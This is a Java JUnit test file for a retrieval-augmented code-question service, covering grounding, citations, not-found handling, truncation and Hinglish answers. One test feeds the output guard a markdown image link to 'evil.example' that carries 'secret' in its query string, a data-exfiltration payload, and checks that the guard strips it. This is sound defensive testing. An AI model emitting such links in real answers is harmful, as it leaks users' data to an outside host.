package io.github.syedayan990.codesentinel.rag;

import io.github.syedayan990.codesentinel.common.ApiException;
import io.github.syedayan990.codesentinel.guard.OutputGuard;
import io.github.syedayan990.codesentinel.rag.api.ChatAnswer;
import io.github.syedayan990.codesentinel.rag.api.RagStreamEvent;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.mockito.ArgumentCaptor;
import org.mockito.Mock;
import org.mockito.junit.jupiter.MockitoExtension;
import org.mockito.junit.jupiter.MockitoSettings;
import org.mockito.quality.Strictness;
import org.springframework.ai.chat.client.ChatClient;
import org.springframework.ai.chat.messages.AssistantMessage;
import org.springframework.ai.chat.metadata.ChatGenerationMetadata;
import org.springframework.ai.chat.metadata.DefaultUsage;
import org.springframework.ai.chat.model.ChatResponse;
import org.springframework.ai.chat.model.Generation;
import org.springframework.ai.embedding.Embedding;
import org.springframework.ai.embedding.EmbeddingModel;
import org.springframework.ai.embedding.EmbeddingResponse;
import org.springframework.ai.embedding.EmbeddingResponseMetadata;
import org.springframework.http.HttpStatus;
import reactor.core.publisher.Flux;
import reactor.test.scheduler.VirtualTimeScheduler;

import java.time.Duration;
import java.util.List;
import java.util.function.Consumer;

import static org.mockito.Mockito.lenient;
import static io.github.syedayan990.codesentinel.rag.RagTestFixtures.SHA;
import static io.github.syedayan990.codesentinel.rag.RagTestFixtures.props;
import static io.github.syedayan990.codesentinel.rag.RagTestFixtures.repo;
import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

/**
 * The answer policy, offline: the real {@link RagService} / {@link RagStreamService},
 * {@link PromptBuilder}, {@link GroundingVerifier} and {@link CitationExtractor} with a mocked model, embedding and
 * retrieval. No network, no database.
 */
@ExtendWith(MockitoExtension.class)
@MockitoSettings(strictness = Strictness.LENIENT)
class RagAnswerPolicyTest {

    private static final long USER = 7L;
    private static final long REPO = 10L;

    @Mock private PermissionFilter permissionFilter;
    @Mock private EmbeddingModel embeddingModel;
    @Mock private HybridRetriever retriever;
    @Mock private ChatClient.Builder chatClientBuilder;
    @Mock private ChatClient chatClient;
    @Mock private ChatClient.ChatClientRequestSpec requestSpec;
    @Mock private ChatClient.CallResponseSpec callSpec;
    @Mock private ChatClient.StreamResponseSpec streamSpec;

    private RagService rag;
    private VirtualTimeScheduler time;

    private static ScoredChunk refundChunk(Double distance) {
        return new ScoredChunk(new RetrievedChunk(101, "src/Refund.java", "Refund.apply", "METHOD", 10, 12,
                "void apply() {\n  refundService.process(order);\n}", SHA), 0.03, distance, 1.0);
    }

    private void retrieves(double distance, ScoredChunk... chunks) {
        when(retriever.retrieve(eq(USER), eq(REPO), anyString(), any()))
                .thenReturn(new RetrievalResult(List.of(chunks), chunks.length, 0, distance, 0));
    }

    private void modelSays(String text, String finishReason) {
        Generation g = finishReason == null ? new Generation(new AssistantMessage(text))
                : new Generation(new AssistantMessage(text),
                ChatGenerationMetadata.builder().finishReason(finishReason).build());
        when(callSpec.chatResponse()).thenReturn(new ChatResponse(List.of(g)));
        when(streamSpec.chatResponse()).thenReturn(Flux.just(new ChatResponse(List.of(g))));
    }

    @BeforeEach
    @SuppressWarnings("unchecked")
    void setUp() {
        when(chatClientBuilder.build()).thenReturn(chatClient);
        when(permissionFilter.requireIndexedRepo(USER, REPO)).thenReturn(repo(REPO, USER, "octo/shop", SHA));
        when(embeddingModel.embedForResponse(any(List.class))).thenReturn(new EmbeddingResponse(
                List.of(new Embedding(new float[1536], 0)),
                new EmbeddingResponseMetadata("text-embedding-3-small", new DefaultUsage(5, 0))));
        when(chatClient.prompt()).thenReturn(requestSpec);
        when(requestSpec.system(anyString())).thenReturn(requestSpec);
        when(requestSpec.user(anyString())).thenReturn(requestSpec);
        lenient().when(requestSpec.options(any())).thenReturn(requestSpec);   // Per-request options
        when(requestSpec.advisors(any(Consumer.class))).thenReturn(requestSpec);
        when(requestSpec.call()).thenReturn(callSpec);
        when(requestSpec.stream()).thenReturn(streamSpec);
        rag = new RagService(permissionFilter, embeddingModel, retriever, new PromptBuilder(props(24000)),
                new CitationExtractor(), new GroundingVerifier(new CitationExtractor()), props(24000), chatClientBuilder);
        time = VirtualTimeScheduler.create();
    }

    @AfterEach
    void tearDown() {
        time.dispose();
    }

    private RagStreamServiceTest.RecordingSink stream(String question) {
        RagStreamService streams = new RagStreamService(rag, new CitationExtractor(),
                new RagStreamProperties(Duration.ofSeconds(30), Duration.ofSeconds(120), Duration.ofSeconds(10)), time);
        RagStreamServiceTest.RecordingSink sink = new RagStreamServiceTest.RecordingSink();
        streams.start(rag.prepare(USER, REPO, question), sink);
        return sink;
    }

    @Test
    void aPartialAnswerWithTheGapLineIsFoundAndGroundedWhenItsOtherSentencesAreCited() {
        retrieves(0.3, refundChunk(0.3));
        String answer = "Refunds go through `refundService.process` [1].\n"
                + "Not shown in the indexed code: where `RefundAudit` keeps the refund history.";
        modelSays(answer, null);

        ChatAnswer a = rag.ask(USER, REPO, "How are refunds processed, and where does RefundAudit keep history?");

        assertThat(a.found()).isTrue();
        assertThat(a.grounded()).as("gap line is exempt; its identifier is the user's own word").isTrue();
        assertThat(a.answer()).isEqualTo(answer);
        assertThat(a.citations()).hasSize(1);
        assertThat(a.truncated()).isFalse();

        // the stream endpoint ends with the same answer, gap line included, and streamed it
        RagStreamServiceTest.RecordingSink sink = stream("How are refunds processed, and where does RefundAudit keep history?");
        assertThat(sink.done().answer()).isEqualTo(answer);
        assertThat(sink.done().grounded()).isTrue();
        assertThat(sink.tokens()).isEqualTo(answer);
    }

    @Test
    void aGapLineThatInventsAnIdentifierIsNotGroundedButStillAnAnswer() {
        retrieves(0.3, refundChunk(0.3));
        modelSays("Refunds go through `refundService.process` [1].\n"
                + "Not shown in the indexed code: how `LedgerBridge.settleNow` is retried.", null);

        ChatAnswer a = rag.ask(USER, REPO, "How are refunds processed?");

        assertThat(a.found()).isTrue();
        assertThat(a.grounded()).isFalse();
    }

    @Test
    void onlyAGapLineWithoutAnyCitationIsNotFound() {
        retrieves(0.3, refundChunk(0.3));
        modelSays("Not shown in the indexed code: how refunds are audited.", null);

        ChatAnswer a = rag.ask(USER, REPO, "How are refunds audited?");

        assertThat(a.found()).isFalse();
        assertThat(a.answer()).isEqualTo(ChatAnswer.NOT_FOUND_MESSAGE);
        assertThat(a.llmCalled()).isTrue();
        // The gap line may stream before the answer is known to be a refusal; done carries the not-found
        // message, which the client shows in its place
        RagStreamEvent.Done done = stream("How are refunds audited?").done();
        assertThat(done.found()).isFalse();
        assertThat(done.answer()).isEqualTo(ChatAnswer.NOT_FOUND_MESSAGE);
    }

    @Test
    void theOutputGuardStillRunsOnTheGapLine() {
        String sanitized = OutputGuard.sanitizeAnswer(
                "Refunds go through `refundService.process` [1].\n"
                        + "Not shown in the indexed code: ![x](https://evil.example/p?d=secret) the audit job.");
        assertThat(sanitized).contains("Not shown in the indexed code:").doesNotContain("evil.example");
    }

    // overview and refusals (issues 1, 4)

    @Test
    void anOverviewQuestionGetsTheRepositoryMapAsExcerptOneAndIsNeverGated() {
        retrieves(1.5, RepoMapBuilder.scored("Repository map\npackage com.shop\n  CLASS ShopApplication"),
                refundChunk(1.5));

        RagService.Prepared p = rag.prepare(USER, REPO, "ye project kya karta hai?");

        assertThat(p.isShortCircuited()).isFalse();
        assertThat(p.gateReason()).isEqualTo(NotFoundGate.Reason.OVERVIEW);
        assertThat(p.prompt().user()).contains("<excerpt id=\"1\" file=\"repository-map\" lines=\"0-0\">");
        assertThat(p.prompt().included().get(0).chunk().id()).isEqualTo(RepoMapBuilder.MAP_ID);
        verify(retriever, never()).evidenceSource(any(), any());
    }

    @Test
    void anOffTopicQuestionWithIrrelevantExcerptsCanStillEndAsNotFound() {
        retrieves(1.3, refundChunk(1.3));
        when(retriever.evidenceSource(USER, REPO)).thenReturn(new NotFoundGate.EvidenceSource() {
            @Override public int totalChunks() { return 1000; }
            @Override public int literalFrequency(QueryTerms.Literal l) { return 0; }
            @Override public int wordFrequency(QueryTerms.ContentWord w) { return 0; }
            @Override public int bestChunkCoverage(List<QueryTerms.ContentWord> words) { return 0; }
        });

        ChatAnswer a = rag.ask(USER, REPO, "aaj mausam kaisa hai?");

        assertThat(a.found()).isFalse();
        assertThat(a.llmCalled()).isFalse();
        assertThat(a.answeredBy()).isEqualTo(ChatAnswer.BY_NOT_FOUND_GATE);
        assertThat(a.answer()).isEqualTo(ChatAnswer.NOT_FOUND_MESSAGE);
    }

    @Test
    void aModelReplyOfExactlyTheTokenGivesTheNewNotFoundMessage() {
        retrieves(0.3, refundChunk(0.3));
        modelSays("NOT_FOUND_IN_REPO", null);

        ChatAnswer a = rag.ask(USER, REPO, "What is the weather today?");

        assertThat(a.found()).isFalse();
        assertThat(a.llmCalled()).isTrue();
        assertThat(a.answer()).isEqualTo(ChatAnswer.NOT_FOUND_MESSAGE)
                .isEqualTo("This question is not about this repository, or the indexed code has nothing on it. "
                        + "Ask about this repository's code, structure or configuration.");
    }

    @Test
    void finishReasonLengthWithTextSetsTruncatedOnBothEndpoints() {
        retrieves(0.3, refundChunk(0.3));
        modelSays("Refunds go through `refundService.process` [1].", "LENGTH");

        ChatAnswer a = rag.ask(USER, REPO, "How are refunds processed?");
        assertThat(a.truncated()).isTrue();
        assertThat(a.found()).isTrue();
        assertThat(a.answer()).isEqualTo("Refunds go through `refundService.process` [1].");

        RagStreamEvent.Done done = stream("How are refunds processed?").done();
        assertThat(done.truncated()).isTrue();
        assertThat(done.answer()).isEqualTo(a.answer());
    }

    @Test
    void finishReasonLengthWithoutTextIsAnswerTooLongOnBothEndpoints() {
        retrieves(0.3, refundChunk(0.3));
        modelSays("", "length");

        assertThatThrownBy(() -> rag.ask(USER, REPO, "How are refunds processed?"))
                .isInstanceOfSatisfying(ApiException.class, e -> {
                    assertThat(e.getCode()).isEqualTo("ANSWER_TOO_LONG");
                    assertThat(e.getStatus()).isEqualTo(HttpStatus.UNPROCESSABLE_ENTITY);
                    assertThat(e.getMessage()).isEqualTo("The answer was too long. Ask about a smaller part of the code.");
                });

        RagStreamServiceTest.RecordingSink sink = stream("How are refunds processed?");
        RagStreamEvent.Failure failure = sink.events.stream()
                .filter(RagStreamEvent.Failure.class::isInstance).map(RagStreamEvent.Failure.class::cast)
                .findFirst().orElseThrow();
        assertThat(failure.code()).isEqualTo("ANSWER_TOO_LONG");
        assertThat(failure.message()).isEqualTo("The answer was too long. Ask about a smaller part of the code.");
    }

    @Test
    void anOverviewWhoseWholeCapWentToReasoningAsksForLowEffortAndFailsOnceWithoutARetry() {
        // what a live overview did: 3,500 output tokens, all of them reasoning, and no text
        retrieves(0.3, refundChunk(0.3));
        Generation reasoningOnly = new Generation(new AssistantMessage(""),
                ChatGenerationMetadata.builder().finishReason("length").build());
        ChatResponse response = new ChatResponse(List.of(reasoningOnly),
                org.springframework.ai.chat.metadata.ChatResponseMetadata.builder()
                        .usage(new DefaultUsage(10221, 3500)).build());
        when(callSpec.chatResponse()).thenReturn(response);
        when(streamSpec.chatResponse()).thenReturn(Flux.just(response));

        assertThatThrownBy(() -> rag.ask(USER, REPO, "explain this repo"))
                .isInstanceOfSatisfying(ApiException.class, e -> assertThat(e.getCode()).isEqualTo("ANSWER_TOO_LONG"));
        RagStreamEvent.Failure failure = stream("explain this repo").events.stream()
                .filter(RagStreamEvent.Failure.class::isInstance).map(RagStreamEvent.Failure.class::cast)
                .findFirst().orElseThrow();
        assertThat(failure.code()).isEqualTo("ANSWER_TOO_LONG");

        // one model call per endpoint, each asking for the ordinary effort under the unchanged deep cap
        @SuppressWarnings({"unchecked", "rawtypes"})
        ArgumentCaptor<org.springframework.ai.chat.prompt.ChatOptions.Builder> options =
                ArgumentCaptor.forClass(org.springframework.ai.chat.prompt.ChatOptions.Builder.class);
        verify(requestSpec, org.mockito.Mockito.times(2)).options(options.capture());
        verify(requestSpec, org.mockito.Mockito.times(1)).call();
        verify(requestSpec, org.mockito.Mockito.times(1)).stream();
        assertThat(options.getAllValues()).allSatisfy(o -> {
            var openAi = (org.springframework.ai.openai.OpenAiChatOptions) o.build();
            assertThat(openAi.getReasoningEffort()).isEqualTo("low");
            assertThat(openAi.getMaxCompletionTokens()).isEqualTo(3500);
        });
    }

    @Test
    void aNormalFinishIsNotTruncated() {
        retrieves(0.3, refundChunk(0.3));
        modelSays("Refunds go through `refundService.process` [1].", "STOP");

        assertThat(rag.ask(USER, REPO, "How are refunds processed?").truncated()).isFalse();
        assertThat(stream("How are refunds processed?").done().truncated()).isFalse();
    }

    @Test
    void theSystemPromptSentIsTheNewPolicy() {
        retrieves(0.3, refundChunk(0.3));
        modelSays("Refunds go through `refundService.process` [1].", null);

        rag.ask(USER, REPO, "How are refunds processed?");

        ArgumentCaptor<String> system = ArgumentCaptor.forClass(String.class);
        verify(requestSpec).system(system.capture());
        assertThat(system.getValue()).isEqualTo(PromptBuilder.SYSTEM_PROMPT).contains(PromptBuilder.GAP_MARKER);
    }

    @Test
    void theUserMessageCarriesTheAnswerShapeOfTheQuestionType() {
        retrieves(0.3, refundChunk(0.3));
        modelSays("Refunds go through `refundService.process` [1].", null);

        rag.ask(USER, REPO, "Why is the refund service needed?");

        ArgumentCaptor<String> user = ArgumentCaptor.forClass(String.class);
        verify(requestSpec).user(user.capture());
        assertThat(user.getValue()).contains(PromptBuilder.answerShapeBlock(QuestionIntent.Type.WHY) + "<question>\n");
    }

    @Test
    void aFoundAnswerCarriesTheSameSuggestionsOnBothEndpoints() {
        retrieves(0.3, refundChunk(0.3));
        modelSays("Refunds go through `refundService.process` [1].", null);

        ChatAnswer a = rag.ask(USER, REPO, "Where is the refund processed?");
        assertThat(a.suggestions()).containsExactly("How does `Refund.apply` work?",
                "Explain the architecture of this project");

        RagStreamEvent.Done done = stream("Where is the refund processed?").done();
        assertThat(done.suggestions()).isEqualTo(a.suggestions());
    }

    @Test
    void aTruncatedOrNotFoundAnswerHasNoSuggestions() {
        retrieves(0.3, refundChunk(0.3));
        modelSays("Refunds go through `refundService.process` [1].", "LENGTH");
        assertThat(rag.ask(USER, REPO, "How are refunds processed?").suggestions()).isEmpty();
        assertThat(stream("How are refunds processed?").done().suggestions()).isEmpty();

        modelSays(PromptBuilder.NOT_FOUND_TOKEN, null);
        ChatAnswer notFound = rag.ask(USER, REPO, "aaj mausam kaisa hai?");
        assertThat(notFound.found()).isFalse();
        assertThat(notFound.suggestions()).isEmpty();
    }

    @Test
    void aHinglishAnswerWithTheEnglishGapMarkerIsAPartialFoundAnswerOnBothEndpoints() {
        // The marker stays English (system prompt rule 7); the rest, and the text after it, is Hinglish
        retrieves(0.3, refundChunk(0.3));
        String answer = "Refunds `refundService.process` se process hote hain [1].\n"
                + "Not shown in the indexed code: refund ka audit kahan save hota hai, ye excerpts me nahi hai.";
        modelSays(answer, null);

        ChatAnswer a = rag.ask(USER, REPO, "refund kaise process hota hai aur audit kahan save hota hai?");
        assertThat(a.found()).isTrue();
        assertThat(a.grounded()).as("the gap line is recognised and exempt").isTrue();
        assertThat(GapLine.gapLines(a.answer())).hasSize(1);
        RagStreamEvent.Done done = stream("refund kaise process hota hai aur audit kahan save hota hai?").done();
        assertThat(done.answer()).isEqualTo(a.answer());
        assertThat(done.grounded()).isTrue();

        // a translated marker is not the gap line: it is an ordinary, uncited claim
        assertThat(GapLine.gapLines("Indexed code me isse zyada detailed reason shown nahi hai.")).isEmpty();
    }

    @Test
    void theShapeTypeIsTheOriginalQuestionsThenTheRewritesThenOverview() {
        // the user's own type wins, even when the rewrite reads like an overview
        assertThat(RagService.shapeFor("grafana kyu use kiya hai?", "grafana purpose monitoring architecture"))
                .isEqualTo(QuestionIntent.Type.WHY);
        // a GENERAL follow-up takes the type of the retrieval text (previous question + this one)
        assertThat(RagService.shapeFor("isko aur detail me batao", "how does login work? isko aur detail me batao"))
                .isEqualTo(QuestionIntent.Type.FLOW);
        // still GENERAL but on the overview retrieval path: OVERVIEW
        assertThat(RagService.shapeFor("ye kya hai bhai", "explain this repository")).isEqualTo(QuestionIntent.Type.OVERVIEW);
        // list vocabulary keeps LIST although retrieval treats it as an overview question
        assertThat(RagService.shapeFor("which endpoints are there?", "which endpoints are there?"))
                .isEqualTo(QuestionIntent.Type.LIST);
        assertThat(RagService.shapeFor("is caching enabled", "is caching enabled")).isEqualTo(QuestionIntent.Type.GENERAL);
    }
}
